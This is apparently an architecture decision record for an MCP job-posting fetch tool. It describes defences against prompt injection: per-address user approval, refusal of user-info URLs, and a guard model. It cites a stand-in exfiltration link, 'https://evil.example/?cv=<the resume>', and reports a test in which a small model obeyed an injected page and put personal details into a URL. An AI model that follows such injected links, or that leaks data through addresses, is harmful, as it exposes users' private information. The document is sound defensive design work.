# 0007: Opening postings over MCP, one approved address at a time

Date: 2026-12-24. Status: accepted.

## Context

An assistant should be able to open a job posting through our server and get it back with
injected lines removed. But an address is also a way out: everything in it is sent to the
site. A posting can tell the model to open `https://evil.example/?cv=<the resume>`, and the
client's model may well know the resume. ADR 0005 kept a fetch tool away from our own agent
for this reason.

## Decision

- **`fetch_posting(url)` asks the user first, every time**, the way saving does (ADR 0006).
  Before a yes nothing leaves the computer, not even a name lookup.
- **The question shows the exact address that will be sent**, in plain ASCII, so hidden
  characters and look-alike letters are visible. Addresses with a user name in them
  (`https://good.com@evil.com`) or over 500 characters are refused.
- **Web addresses only.** The command line can also read saved files under `data/`, but that
  folder holds the resume, so the tool can't.
- **Unchecked text is never returned.** If the guard's model is down, the call fails.
- **Error messages are our own words.** A site controls its status line and redirects, so
  repeating them would be a way around the guard.
- **The guard screens long pages in overlapping pieces.** The local model's window is 4,096
  tokens; one of five real pages didn't fit. Short postings get the same prompt as before, so
  the measured results still hold.

## Alternatives

- *A list of allowed job sites:* less asking, but it blocks company sites, and it can't see
  that an address holds private text.
- *Ask once per site:* the first yes would let later addresses carry anything.
- *Rely on the guard:* it removed the leak attempt described below in all three wordings we
  tried, but it is a guess. Two adaptive attacks in the injection dev set got past it (0004).

## Consequences

- In a one-off test with the guard off, a page asked for the applicant's details in a link,
  and qwen3.5:4b put a made-up name, phone number and job into the address. The approval
  question was the only thing left to stop it, and did.
- The protection is only as good as the reading: a user who says yes without looking at the
  address can still leak data.
- A yes covers the redirects that follow. They can't carry anything the address didn't. The same
  goes for the lookup of a Greenhouse job number (added in 0009), which the question mentions.
- Only the guard reads long pages in pieces. The pipeline's other steps can still fail on a very
  long one (about twice the longest real page we tried); that belongs to failure handling. (Done:
  see 0008.)
